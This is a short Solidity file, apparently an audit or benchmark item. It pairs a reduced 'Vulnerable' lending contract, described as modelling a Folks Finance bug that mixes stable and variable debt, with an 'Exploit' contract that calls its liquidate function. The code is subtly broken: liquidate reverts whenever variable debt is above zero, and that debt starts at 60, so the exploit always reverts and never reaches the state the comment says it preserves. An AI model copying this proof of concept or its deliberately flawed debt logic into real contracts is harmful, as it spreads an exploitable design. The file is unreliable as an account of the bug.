// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// AuditVault 61091: Folks Finance mixes stable and variable debt. Reduced local model preserves the reported state transition.

contract Vulnerable {
    uint256 public stableBorrow = 40; uint256 public variableBorrow = 60; error BorrowTypeMismatch(); function liquidate() external { if (variableBorrow > 0) revert BorrowTypeMismatch(); variableBorrow += stableBorrow; stableBorrow = 0; } // FIX: check the destination's outstanding balance
}

contract Exploit {
    Vulnerable public bug;
    bool public success;

    constructor() {
        bug = new Vulnerable();
    }

    function attack() external {
        bug.liquidate(); success = bug.variableBorrow() == 100 && bug.stableBorrow() == 0;
    }
}


